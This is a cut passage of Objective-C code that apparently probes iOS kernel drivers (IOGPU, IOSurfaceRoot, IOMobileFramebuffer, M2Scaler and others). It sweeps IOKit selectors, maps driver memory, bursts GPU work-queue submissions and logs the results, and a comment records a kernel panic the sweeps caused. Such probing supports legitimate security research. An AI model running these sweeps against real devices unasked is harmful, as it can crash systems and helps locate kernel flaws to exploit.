                    [report appendFormat:@"  IOGPU sched_race: [cls=(ok=%d,inv=%d,err=%d:0x%x), del=(ok=%d,burst=%d,maxB=%d,bInv=%d,bErr=%d:0x%x,inv=%d,err=%d:0x%x,d7=%d:0x%x,post=0x%x), cqDel=(ok=%d,burst=%d,err=%d:0x%x), mapRace=(ok=%d,err=%d:0x%x,s9=%d:0x%x,nzSt=%d:0x%x)]\n",
                     srClsOk, srClsInv, srClsErr, srFirstClsErr, srDelOk, srDelBurstOk, srDelBurstMax, srDelBurstInv, srDelBurstErr, srDelBurstFirstErr, srDelInv, srDelErr, srFirstDelErr, srDel7ErrCnt, srDel7FirstErr, srPostDelKr,
                     cqOnlyOk, cqOnlyBurst, cqOnlyErr, cqOnlyFirstErr,
                     mapOk, mapErr, mapFirstErr, mapS9Err, mapS9FirstErr, mapNzSt, mapFirstNzSt];

                    // 27.0->27.2 IOGPUFamily (162.11->162.13) workQueue NoResources->NoMemory burst boundary
                    if (gpuSvc && cqHitSz >= 64 && subHitSz >= 32) {
                        kp_io_connect_t wqConn = 0;
                        int wqSubOk = 0, wqNoMem = 0, wqNoRes = 0, wqOthErr = 0;
                        kern_return_t wqFirstErr = KERN_SUCCESS;
                        if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &wqConn) == KERN_SUCCESS && wqConn) {
                            uint8_t *wqCqIn = (uint8_t *)calloc(1, cqHitSz);
                            uint8_t wqCqOut[16] = {0}; size_t wqCqOutSz = sizeof(wqCqOut); uint32_t wqCqId = 0;
                            if (wqCqIn && io->callMethod(wqConn, 6, NULL, 0, wqCqIn, cqHitSz, NULL, NULL, wqCqOut, &wqCqOutSz) == KERN_SUCCESS) {
                                memcpy(&wqCqId, wqCqOut, 4);
                            }
                            if (wqCqIn) free(wqCqIn);
                            uint64_t wqNqOut[2] = {0}; size_t wqNqOutSz = sizeof(wqNqOut);
                            uint64_t wqNqArgs[2] = { 0x1000ULL, 1ULL };
                            kern_return_t wqNqKr = io->callMethod(wqConn, 14, wqNqArgs, 2, NULL, 0, NULL, NULL, wqNqOut, &wqNqOutSz);
                            uint32_t wqNqId = (wqNqKr == KERN_SUCCESS) ? (uint32_t)(wqNqOut[1] & 0xffffffffULL) : 0;
                            if (wqCqId && wqNqKr == KERN_SUCCESS && wqNqId) {
                                uint64_t wqSnq[2] = { (uint64_t)wqCqId, (uint64_t)wqNqId };
                                io->callMethod(wqConn, 24, wqSnq, 2, NULL, 0, NULL, NULL, NULL, NULL);
                            }
                            uint64_t wqSArgs[2] = { 0x4000, 0 }; uint64_t wqCmd[2] = {0}, wqSeg[2] = {0}; size_t wqCmdSz = sizeof(wqCmd), wqSegSz = sizeof(wqSeg);
                            kern_return_t wC1 = io->callMethod(wqConn, 12, wqSArgs, 2, NULL, 0, NULL, NULL, wqCmd, &wqCmdSz);
                            kern_return_t wC2 = io->callMethod(wqConn, 12, wqSArgs, 2, NULL, 0, NULL, NULL, wqSeg, &wqSegSz);
                            uint8_t *wqCbIn = (uint8_t *)calloc(1, subHitSz);
                            if (wqCqId && wC1 == KERN_SUCCESS && wC2 == KERN_SUCCESS && wqCmd[0] && wqSeg[0] && wqCbIn) {
                                uint32_t *wSegP = (uint32_t *)(uintptr_t)wqSeg[0];
                                memset(wSegP, 0, 0x200);
                                uint32_t wCid = 2U, wCs = 0x10U;
                                wSegP[0] = 1; wSegP[2] = 1U; wSegP[3] = 0xC0000001U; wSegP[4] = 0U; wSegP[5] = wCs;
                                uint8_t *wBase = (uint8_t *)(uintptr_t)wqCmd[0];
                                memset(wBase, 0, 0x100);
                                uint64_t wSleepMs = 5ULL;
                                memcpy(wBase + 0, &wCid, 4); memcpy(wBase + 4, &wCs, 4); memcpy(wBase + 8, &wSleepMs, 8);
                                uint32_t wCmdId = (uint32_t)(wqCmd[1] >> 32), wSegId = (uint32_t)(wqSeg[1] >> 32);
                                memset(wqCbIn, 0, subHitSz);
                                memcpy(wqCbIn + 0, &wCmdId, 4); memcpy(wqCbIn + 4, &wSegId, 4); memcpy(wqCbIn + 16, &wCs, 4);
                                for (int bi = 0; bi < 64; bi++) {
                                    uint64_t sc25w[4] = { (uint64_t)wqCqId, 0, 1, (uint64_t)subHitSz };
                                    uint32_t oc25w = 1; uint64_t out25w = 0;
                                    kern_return_t br = io->callMethod(wqConn, 25, sc25w, 4, wqCbIn, subHitSz, &out25w, &oc25w, NULL, NULL);
                                    if (br == KERN_SUCCESS) wqSubOk++;
                                    else if (br == (kern_return_t)0xe00002bd) wqNoMem++;
                                    else if (br == (kern_return_t)0xe00002be) wqNoRes++;
                                    else { if (wqOthErr == 0) wqFirstErr = br; wqOthErr++; }
                                }
                            }
                            if (wqCbIn) free(wqCbIn);
                            if (wqCqId) {
                                uint64_t dwCq = (uint64_t)wqCqId;
                                io->callMethod(wqConn, 7, &dwCq, 1, NULL, 0, NULL, NULL, NULL, NULL);
                            }
                            io->serviceClose(wqConn);
                            uint32_t wo1 = 0, wo2 = 0, wo3 = 0;
                            KPQueryRegionTopObjID((vm_address_t)wqCmd[0], &wo1, NULL);
                            KPQueryRegionTopObjID((vm_address_t)wqSeg[0], &wo2, NULL);
                            KPDeallocateIfSameObj((vm_address_t)wqCmd[0], 0x4000, wo1);
                            KPDeallocateIfSameObj((vm_address_t)wqSeg[0], 0x4000, wo2);
                            if (wqNqKr == KERN_SUCCESS && wqNqOut[0]) {
                                KPQueryRegionTopObjID((vm_address_t)wqNqOut[0], &wo3, NULL);
                                KPDeallocateIfSameObj((vm_address_t)wqNqOut[0], 0x8000, wo3);
                            }
                        }
                        [report appendFormat:@"  IOGPU wq_burst(162.13): ok=%d nomem=%d nores=%d oth=%d(0x%x)\n",
                         wqSubOk, wqNoMem, wqNoRes, wqOthErr, wqFirstErr];
                    }
                }
            }
        }
        if (pTokKr == KERN_SUCCESS && pTok[0]) {
            io->callMethod(gpuConn, 41, &pTok[0], 1, NULL, 0, NULL, NULL, NULL, NULL);
        }
        if (srS_ac) io->objectRelease(srS_ac);
        io->serviceClose(gpuConn);
    }
    if (gpuSvc) io->objectRelease(gpuSvc);

    [KPLog.shared append:@"[iokit.selectors] start IOSurfaceRoot t=0 probe"];
    // 1B) IOSurfaceRoot t=0 mapMemory + sel[30/36/37]
    CFMutableDictionaryRef srMatch2 = io->matching("IOSurfaceRoot");
    kp_io_service_t srSvc2 = srMatch2 ? io->getMatchingService(0, srMatch2) : 0;
    kp_io_connect_t srConn2 = 0;
    if (srSvc2 && io->serviceOpen(srSvc2, mach_task_self(), 0, &srConn2) == KERN_SUCCESS && srConn2) {
        NSMutableArray<NSString *> *srMaps = [NSMutableArray array];
        if (io->mapMemory) {
            for (uint32_t mt = 0; mt <= 4; mt++) {
                mach_vm_address_t ma = 0;
                mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory(srConn2, mt, mach_task_self(), &ma, &ms, 1);
                if (mkr == KERN_SUCCESS && ma) {
                    [srMaps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                    if (io->unmapMemory) io->unmapMemory(srConn2, mt, mach_task_self(), ma);
                } else if (mkr != (kern_return_t)0xe00002c7) {
                    [srMaps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                }
            }
        }
        uint64_t sidArg = (uint64_t)liveSid;
        uint64_t sid2[2] = { (uint64_t)liveSid, 0 };
        uint64_t sid2_1[2] = { (uint64_t)liveSid, 1 };
        uint64_t o36[4] = {0}; uint32_t c36 = 2;
        kern_return_t k30 = io->callMethod(srConn2, 30, &sidArg, 1, NULL, 0, NULL, NULL, NULL, NULL);
        kern_return_t k36 = io->callMethod(srConn2, 36, &sidArg, 1, NULL, 0, o36, &c36, NULL, NULL);
        uint64_t o36_2[4] = {0}; uint32_t c36_2 = 2;
        kern_return_t k36_2 = io->callMethod(srConn2, 36, sid2, 2, NULL, 0, o36_2, &c36_2, NULL, NULL);
        uint64_t sr32Out = 0; uint32_t sr32Cnt = 1;
        kern_return_t k32b = io->callMethod(srConn2, 32, NULL, 0, NULL, 0, &sr32Out, &sr32Cnt, NULL, NULL);
        size_t sr32Nz = 0;
        if (k32b == KERN_SUCCESS && sr32Out) {
            const volatile uint64_t *p32 = (const volatile uint64_t *)(uintptr_t)sr32Out;
            for (size_t qi = 0; qi < 2048; qi++) {
                if (p32[qi] != 0) sr32Nz++;
            }
        }
        kern_return_t k37 = io->callMethod(srConn2, 37, sid2, 2, NULL, 0, NULL, NULL, NULL, NULL);
        kern_return_t k37_1 = io->callMethod(srConn2, 37, sid2_1, 2, NULL, 0, NULL, NULL, NULL, NULL);
        NSMutableArray<NSString *> *srRichHits = [NSMutableArray array];
        uint8_t srDyn[256] = {0};
        if (liveSid) memcpy(srDyn, &liveSid, sizeof(liveSid));
        size_t srInSz[] = { 16, 24, 32, 48, 80, 96, 128, 256 };
        struct { uint32_t sc; size_t st; } srOut[] = { {1,0}, {2,0}, {0,16}, {0,64}, {0,128}, {0,256}, {0,0} };
        for (uint32_t sel = 0; sel <= 47; sel++) {
            if (sel == 1 || sel == 19 || sel == 30 || sel == 32 || sel == 36 || sel == 37) continue;
            BOOL hit = NO;
            for (size_t si = 0; si < sizeof(srInSz) / sizeof(srInSz[0]) && !hit; si++) {
                for (size_t oi = 0; oi < sizeof(srOut) / sizeof(srOut[0]); oi++) {
                    uint64_t ob[4] = {0};
                    uint8_t sb[256] = {0};
                    uint32_t oc = srOut[oi].sc;
                    size_t stc = srOut[oi].st;
                    kern_return_t r = io->callMethod(srConn2, sel, NULL, 0, srDyn, srInSz[si],
                                                     oc ? ob : NULL, oc ? &oc : NULL,
                                                     stc ? sb : NULL, stc ? &stc : NULL);
                    if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                        [srRichHits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(sc=%u,st=%zu)", sel, srInSz[si], r, oc, stc]];
                        hit = YES;
                        break;
                    }
                }
            }
        }
        [report appendFormat:@"  IOSurfaceRoot t=0 map=[%@] sel30=0x%x sel36=(0x%x[0x%llx,0x%llx],2sc=0x%x) sel32=(0x%x,nz=%zu) sel37=(0x%x,0x%x) rich=[%@]\n",
         srMaps.count ? [srMaps componentsJoinedByString:@","] : @"none", k30, k36, o36[0], o36[1], k36_2, k32b, sr32Nz, k37, k37_1,
         srRichHits.count ? [srRichHits componentsJoinedByString:@","] : @"none"];
        io->serviceClose(srConn2);
    }
    if (srSvc2) io->objectRelease(srSvc2);

    [KPLog.shared append:@"[iokit.selectors] start AppleJPEGDriver t=0,1 probe"];
    // 1C) AppleJPEGDriver t=0,1 struct input sweep (st32 / st128 / 2-scalar)
    for (uint32_t jt = 0; jt <= 1; jt++) {
        CFMutableDictionaryRef jMatch = io->matching("AppleJPEGDriver");
        kp_io_service_t jSvc = jMatch ? io->getMatchingService(0, jMatch) : 0;
        kp_io_connect_t jConn = 0;
        if (jSvc && io->serviceOpen(jSvc, mach_task_self(), jt, &jConn) == KERN_SUCCESS && jConn) {
            NSMutableArray<NSString *> *jHits = [NSMutableArray array];
            uint8_t j32[32] = {0}, j128[128] = {0};
            if (liveSid) {
                memcpy(j32, &liveSid, sizeof(liveSid));
                memcpy(j128, &liveSid, sizeof(liveSid));
            }
            uint64_t j2[2] = { (uint64_t)liveSid, 0 };
            for (uint32_t sel = 0; sel <= 31; sel++) {
                kern_return_t r2 = io->callMethod(jConn, sel, j2, 2, NULL, 0, NULL, NULL, NULL, NULL);
                if (r2 != (kern_return_t)0xe00002c7 && r2 != (kern_return_t)0xe00002c2) {
                    [jHits addObject:[NSString stringWithFormat:@"%u(2sc)=0x%x", sel, r2]];
                }
                kern_return_t r32 = io->callMethod(jConn, sel, NULL, 0, j32, sizeof(j32), NULL, NULL, NULL, NULL);
                if (r32 != (kern_return_t)0xe00002c7 && r32 != (kern_return_t)0xe00002c2) {
                    [jHits addObject:[NSString stringWithFormat:@"%u(st32)=0x%x", sel, r32]];
                }
                kern_return_t r128 = io->callMethod(jConn, sel, NULL, 0, j128, sizeof(j128), NULL, NULL, NULL, NULL);
                if (r128 != (kern_return_t)0xe00002c7 && r128 != (kern_return_t)0xe00002c2) {
                    [jHits addObject:[NSString stringWithFormat:@"%u(st128)=0x%x", sel, r128]];
                }
            }
            [report appendFormat:@"  AppleJPEGDriver t=%u non2c2/2c7: [%@]\n",
             jt, jHits.count ? [jHits componentsJoinedByString:@","] : @"none"];
            io->serviceClose(jConn);
        }
        if (jSvc) io->objectRelease(jSvc);
    }

    [KPLog.shared append:@"[iokit.selectors] start IOFB/IOHID/M2Scaler probe"];
    // 2) IOMobileFramebuffer t=0 connected scalar outputs (12,13,19,22,31,33,49,51)
    CFMutableDictionaryRef fbMatch = io->matching("IOMobileFramebuffer");
    kp_io_service_t fbSvc = fbMatch ? io->getMatchingService(0, fbMatch) : 0;
    kp_io_connect_t fbConn = 0;
    if (fbSvc && io->serviceOpen(fbSvc, mach_task_self(), 0, &fbConn) == KERN_SUCCESS && fbConn) {
        uint32_t fbSels[] = { 12, 13, 19, 22, 31, 33, 49, 51 };
        NSMutableArray<NSString *> *fbRes = [NSMutableArray array];
        for (size_t fi = 0; fi < sizeof(fbSels) / sizeof(fbSels[0]); fi++) {
            uint32_t s = fbSels[fi];
            uint64_t inVal = 0;
            uint64_t outS = 0;
            uint32_t outC = (s == 49) ? 1 : 0;
            kern_return_t kr0 = io->callMethod(fbConn, s, &inVal, 1, NULL, 0,
                                               outC ? &outS : NULL, outC ? &outC : NULL, NULL, NULL);
            if (s == 49) {
                [fbRes addObject:[NSString stringWithFormat:@"%u(0->0x%x:0x%llx)", s, kr0, outS]];
            } else {
                [fbRes addObject:[NSString stringWithFormat:@"%u(0->0x%x)", s, kr0]];
            }
        }
        [report appendFormat:@"  IOFB t=0 hits: [%@]\n", [fbRes componentsJoinedByString:@", "]];
        NSMutableArray<NSString *> *fbMaps = [NSMutableArray array];
        if (io->mapMemory) {
            for (uint32_t mt = 0; mt <= 16; mt++) {
                mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory(fbConn, mt, mach_task_self(), &ma, &ms, 1);
                if (mkr == KERN_SUCCESS && ma) {
                    [fbMaps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                    if (io->unmapMemory) io->unmapMemory(fbConn, mt, mach_task_self(), ma);
                } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                    [fbMaps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                }
            }
        }
        NSMutableArray<NSString *> *fbRich = [NSMutableArray array];
        // Guarded out in 5.0.14: sweeping IOFB t=0 (0..105) with zeroed/sid structs triggers
        // IOMFB MemDescRelay::withAddressRangeAligned panic (@MemDescRelay.cpp:324, 2026-12-06 05:12:25).
        // Keep scalar-only sweep (scCnt=2..4) and skip the unvalidated struct sweep.
        uint64_t fbSc[4] = { (uint64_t)liveSid, 0, 0, 0 };
        struct { uint32_t sc; size_t st; } fbOut[] = { {0,0}, {1,0}, {2,0}, {0,64} };
        for (uint32_t sel = 0; sel <= 105; sel++) {
            for (uint32_t scCnt = 2; scCnt <= 4; scCnt++) {
                BOOL hit = NO;
                for (size_t oi = 0; oi < sizeof(fbOut) / sizeof(fbOut[0]); oi++) {
                    uint64_t ob[4] = {0}; uint8_t sb[64] = {0};
                    uint32_t oc = fbOut[oi].sc; size_t stc = fbOut[oi].st;
                    kern_return_t r = io->callMethod(fbConn, sel, fbSc, scCnt, NULL, 0,
                                                     oc ? ob : NULL, oc ? &oc : NULL,
                                                     stc ? sb : NULL, stc ? &stc : NULL);
                    if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                        [fbRich addObject:[NSString stringWithFormat:@"%u(%usc)=0x%x(sc=%u,st=%zu)", sel, scCnt, r, oc, stc]];
                        hit = YES; break;
                    }
                }
                if (hit) break;
            }
        }
        [report appendFormat:@"  IOFB t=0 map=[%@] rich=[%@]\n",
         fbMaps.count ? [fbMaps componentsJoinedByString:@","] : @"none",
         fbRich.count ? [fbRich componentsJoinedByString:@","] : @"none"];

        // Inspect scalar outputs on confirmed safe IOFB t=0 selectors (14, 50, 53, 72, 81)
        struct { uint32_t sel; uint32_t inCnt; uint32_t outCnt; } fbSafe[] = {
            {14, 2, 1}, {50, 2, 0}, {53, 2, 0}, {72, 4, 0}, {81, 2, 0}
        };
        NSMutableArray<NSString *> *fbSafeOut = [NSMutableArray array];
        for (size_t i = 0; i < sizeof(fbSafe) / sizeof(fbSafe[0]); i++) {
            uint64_t inA[4] = {0}, outA[2] = {0};
            uint32_t oc = fbSafe[i].outCnt;
            kern_return_t skr = io->callMethod(fbConn, fbSafe[i].sel, inA, fbSafe[i].inCnt, NULL, 0,
                                               oc ? outA : NULL, oc ? &oc : NULL, NULL, NULL);
            [fbSafeOut addObject:[NSString stringWithFormat:@"%u=0x%x[0x%llx]", fbSafe[i].sel, skr, outA[0]]];
        }
        [report appendFormat:@"  IOFB t=0 safeOut: [%@]\n", [fbSafeOut componentsJoinedByString:@", "]];
        io->serviceClose(fbConn);
    }
    if (fbSvc) io->objectRelease(fbSvc);

    // 2B) IOMobileFramebuffer t=1, t=2 mapMemory + scalar-only selector comparison (0..63)
    for (uint32_t fbt = 1; fbt <= 2; fbt++) {
        CFMutableDictionaryRef fbM2 = io->matching("IOMobileFramebuffer");
        kp_io_service_t fbS2 = fbM2 ? io->getMatchingService(0, fbM2) : 0;
        kp_io_connect_t fbC2 = 0;
        if (fbS2 && io->serviceOpen(fbS2, mach_task_self(), fbt, &fbC2) == KERN_SUCCESS && fbC2) {
            NSMutableArray<NSString *> *maps = [NSMutableArray array];
            if (io->mapMemory) {
                for (uint32_t mt = 0; mt <= 8; mt++) {
                    mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                    kern_return_t mkr = io->mapMemory(fbC2, mt, mach_task_self(), &ma, &ms, 1);
                    if (mkr == KERN_SUCCESS && ma) {
                        [maps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                        if (io->unmapMemory) io->unmapMemory(fbC2, mt, mach_task_self(), ma);
                    } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                        [maps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                    }
                }
            }
            NSMutableArray<NSString *> *scHits = [NSMutableArray array];
            uint64_t fbSc2[2] = { 0, 0 };
            for (uint32_t sel = 0; sel <= 63; sel++) {
                uint64_t o2[2] = {0}; uint32_t oc2 = 2;
                kern_return_t r1 = io->callMethod(fbC2, sel, fbSc2, 1, NULL, 0, o2, &oc2, NULL, NULL);
                if (r1 != (kern_return_t)0xe00002c7 && r1 != (kern_return_t)0xe00002c2) {
                    [scHits addObject:[NSString stringWithFormat:@"%u(1sc)=0x%x", sel, r1]];
                    continue;
                }
                kern_return_t r2 = io->callMethod(fbC2, sel, fbSc2, 2, NULL, 0, NULL, NULL, NULL, NULL);
                if (r2 != (kern_return_t)0xe00002c7 && r2 != (kern_return_t)0xe00002c2) {
                    [scHits addObject:[NSString stringWithFormat:@"%u(2sc)=0x%x", sel, r2]];
                }
            }
            [report appendFormat:@"  IOFB t=%u map=[%@] scalarHits=[%@]\n",
             fbt, maps.count ? [maps componentsJoinedByString:@","] : @"none",
             scHits.count ? [scHits componentsJoinedByString:@","] : @"none"];
            io->serviceClose(fbC2);
        }
        if (fbS2) io->objectRelease(fbS2);
    }

    // 2C) IOHIDEventService t=2 (AppleARMPMUPowerSensor) mapMemory + scalar probes (0..15)
    CFMutableDictionaryRef hidM = io->matching("IOHIDEventService");
    kp_io_service_t hidS = hidM ? io->getMatchingService(0, hidM) : 0;
    kp_io_connect_t hidC = 0;
    if (hidS && io->serviceOpen(hidS, mach_task_self(), 2, &hidC) == KERN_SUCCESS && hidC) {
        NSMutableArray<NSString *> *hidMaps = [NSMutableArray array];
        if (io->mapMemory) {
            for (uint32_t mt = 0; mt <= 4; mt++) {
                mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory(hidC, mt, mach_task_self(), &ma, &ms, 1);
                if (mkr == KERN_SUCCESS && ma) {
                    [hidMaps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                    if (io->unmapMemory) io->unmapMemory(hidC, mt, mach_task_self(), ma);
                } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                    [hidMaps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                }
            }
        }
        NSMutableArray<NSString *> *hidHits = [NSMutableArray array];
        for (uint32_t sel = 0; sel <= 15; sel++) {
            BOOL hit = NO;
            for (uint32_t scCnt = 1; scCnt <= 4 && !hit; scCnt++) {
                uint64_t inSc[4] = {0}, outSc[4] = {0}; uint32_t oc = 4;
                kern_return_t hr = io->callMethod(hidC, sel, inSc, scCnt, NULL, 0, outSc, &oc, NULL, NULL);
                if (hr != (kern_return_t)0xe00002c7 && hr != (kern_return_t)0xe00002c2) {
                    [hidHits addObject:[NSString stringWithFormat:@"%u(%usc)=0x%x(oc=%u,v=0x%llx)", sel, scCnt, hr, oc, outSc[0]]];
                    hit = YES;
                }
            }
            if (!hit) {
                uint8_t hIn[128] = {0}, hOut[256] = {0};
                size_t hStSzs[] = { 8, 16, 24, 32, 64, 128 };
                for (size_t hi = 0; hi < sizeof(hStSzs) / sizeof(hStSzs[0]) && !hit; hi++) {
                    size_t ho = sizeof(hOut);
                    kern_return_t hr = io->callMethod(hidC, sel, NULL, 0, hIn, hStSzs[hi], NULL, NULL, hOut, &ho);
                    if (hr != (kern_return_t)0xe00002c7 && hr != (kern_return_t)0xe00002c2) {
                        [hidHits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(ost=%zu)", sel, hStSzs[hi], hr, ho]];
                        hit = YES;
                    }
                }
            }
        }
        uint64_t hidS1Out0 = 0, hidS1Out1 = 0;
        uint32_t hidS1Oc = 0;
        kern_return_t hidS1Kr0 = (kern_return_t)0xe00002c7, hidS1Kr1 = (kern_return_t)0xe00002c7;
        for (uint32_t scOutTry = 0; scOutTry <= 4; scOutTry++) {
            uint64_t sc1[1] = { 0 };
            uint64_t out1[4] = {0}; uint32_t oc1 = scOutTry;
            kern_return_t r = io->callMethod(hidC, 1, sc1, 1, NULL, 0, scOutTry ? out1 : NULL, scOutTry ? &oc1 : NULL, NULL, NULL);
            if (r == KERN_SUCCESS) { hidS1Kr0 = r; hidS1Oc = oc1; hidS1Out0 = out1[0]; break; }
        }
        {
            uint64_t sc1v[1] = { 1 };
            uint64_t out1v[4] = {0}; uint32_t oc1v = 4;
            hidS1Kr1 = io->callMethod(hidC, 1, sc1v, 1, NULL, 0, out1v, &oc1v, NULL, NULL);
            if (hidS1Kr1 == KERN_SUCCESS) hidS1Out1 = out1v[0];
        }
        [report appendFormat:@"  IOHID t=2 map=[%@] sel(0..15)=[%@] sel1=(k0=0x%x,oc=%u,v0=0x%llx,k1=0x%x,v1=0x%llx)\n",
         hidMaps.count ? [hidMaps componentsJoinedByString:@","] : @"none",
         hidHits.count ? [hidHits componentsJoinedByString:@","] : @"none",
         hidS1Kr0, hidS1Oc, hidS1Out0, hidS1Kr1, hidS1Out1];
        io->serviceClose(hidC);
    }
    if (hidS) io->objectRelease(hidS);

    // 3) AppleM2ScalerCSCDriver t=0 sel[5] + rich sweep + mapMemory
    CFMutableDictionaryRef m2Match = io->matching("AppleM2ScalerCSCDriver");
    kp_io_service_t m2Svc = m2Match ? io->getMatchingService(0, m2Match) : 0;
    kp_io_connect_t m2Conn = 0;
    if (m2Svc && io->serviceOpen(m2Svc, mach_task_self(), 0, &m2Conn) == KERN_SUCCESS && m2Conn) {
        uint8_t in64[64] = {0};
        if (liveSid) memcpy(in64, &liveSid, sizeof(liveSid));
        uint64_t m2Out = 0;
        uint32_t m2Cnt = 1;
        kern_return_t m2kr = io->callMethod(m2Conn, 5, NULL, 0, in64, sizeof(in64), &m2Out, &m2Cnt, NULL, NULL);
        NSMutableArray<NSString *> *m2Maps = [NSMutableArray array];
        if (io->mapMemory) {
            for (uint32_t mt = 0; mt <= 8; mt++) {
                mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory(m2Conn, mt, mach_task_self(), &ma, &ms, 1);
                if (mkr == KERN_SUCCESS && ma) {
                    [m2Maps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                    if (io->unmapMemory) io->unmapMemory(m2Conn, mt, mach_task_self(), ma);
                } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                    [m2Maps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                }
            }
        }
        NSMutableArray<NSString *> *m2Rich = [NSMutableArray array];
        uint64_t m2Sc[4] = { (uint64_t)liveSid, 0, 0, 0 };
        uint8_t m2Dyn[1024] = {0};
        if (liveSid) memcpy(m2Dyn, &liveSid, sizeof(liveSid));
        size_t m2Szs[] = { 4, 8, 12, 16, 20, 24, 32, 40, 48, 64, 72, 96, 128, 192, 256, 320, 512, 664, 1024 };
        struct { uint32_t sc; size_t st; } m2OutShapes[] = { {0,0}, {1,0}, {0,16}, {0,64}, {0,664} };
        for (uint32_t sel = 0; sel <= 16; sel++) {
            if (sel == 5 || sel == 11) continue;
            BOOL hit = NO;
            for (uint32_t scCnt = 1; scCnt <= 4 && !hit; scCnt++) {
                for (size_t oi = 0; oi < sizeof(m2OutShapes) / sizeof(m2OutShapes[0]); oi++) {
                    uint64_t ob[4] = {0}; uint8_t sb[664] = {0};
                    uint32_t oc = m2OutShapes[oi].sc; size_t stc = m2OutShapes[oi].st;
                    kern_return_t r = io->callMethod(m2Conn, sel, m2Sc, scCnt, NULL, 0,
                                                     oc ? ob : NULL, oc ? &oc : NULL,
                                                     stc ? sb : NULL, stc ? &stc : NULL);
                    if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                        [m2Rich addObject:[NSString stringWithFormat:@"%u(%usc)=0x%x(sc=%u,st=%zu)", sel, scCnt, r, oc, stc]];
                        hit = YES; break;
                    }
                }
            }
            for (size_t si = 0; si < sizeof(m2Szs) / sizeof(m2Szs[0]) && !hit; si++) {
                for (size_t oi = 0; oi < sizeof(m2OutShapes) / sizeof(m2OutShapes[0]); oi++) {
                    uint64_t ob[4] = {0}; uint8_t sb[664] = {0};
                    uint32_t oc = m2OutShapes[oi].sc; size_t stc = m2OutShapes[oi].st;
                    kern_return_t r = io->callMethod(m2Conn, sel, NULL, 0, m2Dyn, m2Szs[si],
                                                     oc ? ob : NULL, oc ? &oc : NULL,
                                                     stc ? sb : NULL, stc ? &stc : NULL);
                    if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                        [m2Rich addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(sc=%u,st=%zu)", sel, m2Szs[si], r, oc, stc]];
                        hit = YES; break;
                    }
                }
            }
            if (!hit) {
                size_t m2MixSz[] = { 16, 64, 128 };
                for (size_t mi = 0; mi < sizeof(m2MixSz) / sizeof(m2MixSz[0]) && !hit; mi++) {
                    kern_return_t r = io->callMethod(m2Conn, sel, m2Sc, 1, m2Dyn, m2MixSz[mi], NULL, NULL, NULL, NULL);
                    if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                        [m2Rich addObject:[NSString stringWithFormat:@"%u(1sc+st%zu)=0x%x", sel, m2MixSz[mi], r]];
                        hit = YES;
                    }
                }
            }
        }
        [report appendFormat:@"  M2Scaler t=0 sel[5](st64): kr=0x%x out=0x%llx map=[%@] rich=[%@]\n",
         m2kr, m2Out,
         m2Maps.count ? [m2Maps componentsJoinedByString:@","] : @"none",
         m2Rich.count ? [m2Rich componentsJoinedByString:@","] : @"none"];
        uint8_t m2Caps[664] = {0};
        size_t m2CapsSz = sizeof(m2Caps);
        kern_return_t m2k11 = io->callMethod(m2Conn, 11, NULL, 0, NULL, 0, NULL, NULL, m2Caps, &m2CapsSz);
        uint64_t m2q[4] = {0};
        memcpy(m2q, m2Caps, sizeof(m2q));
        NSMutableArray<NSString *> *s9Res = [NSMutableArray array];
        size_t s9Szs[] = { 8, 16, 32, 64, 128, 256, 512 };
        for (size_t si = 0; si < sizeof(s9Szs) / sizeof(s9Szs[0]); si++) {
            kern_return_t rk9 = io->callMethod(m2Conn, 9, NULL, 0, m2Dyn, s9Szs[si], NULL, NULL, NULL, NULL);
            [s9Res addObject:[NSString stringWithFormat:@"%zu=0x%x", s9Szs[si], rk9]];
        }
        uint32_t s9NonZero[4] = { liveSid, 64, 64, 1 };
        kern_return_t rk9_nz16 = io->callMethod(m2Conn, 9, NULL, 0, s9NonZero, 16, NULL, NULL, NULL, NULL);
        uint32_t s9Pair[4] = { liveSid, liveSid, 64, 64 };
        kern_return_t rk9_pair16 = io->callMethod(m2Conn, 9, NULL, 0, s9Pair, 16, NULL, NULL, NULL, NULL);
        uint8_t s9Out[664] = {0}; size_t s9OutSz = 664;
        kern_return_t rk9_withOut = io->callMethod(m2Conn, 9, NULL, 0, s9Pair, 16, NULL, NULL, s9Out, &s9OutSz);
        uint64_t s9OutSc[2] = {0}; uint32_t s9OutScCnt = 2;
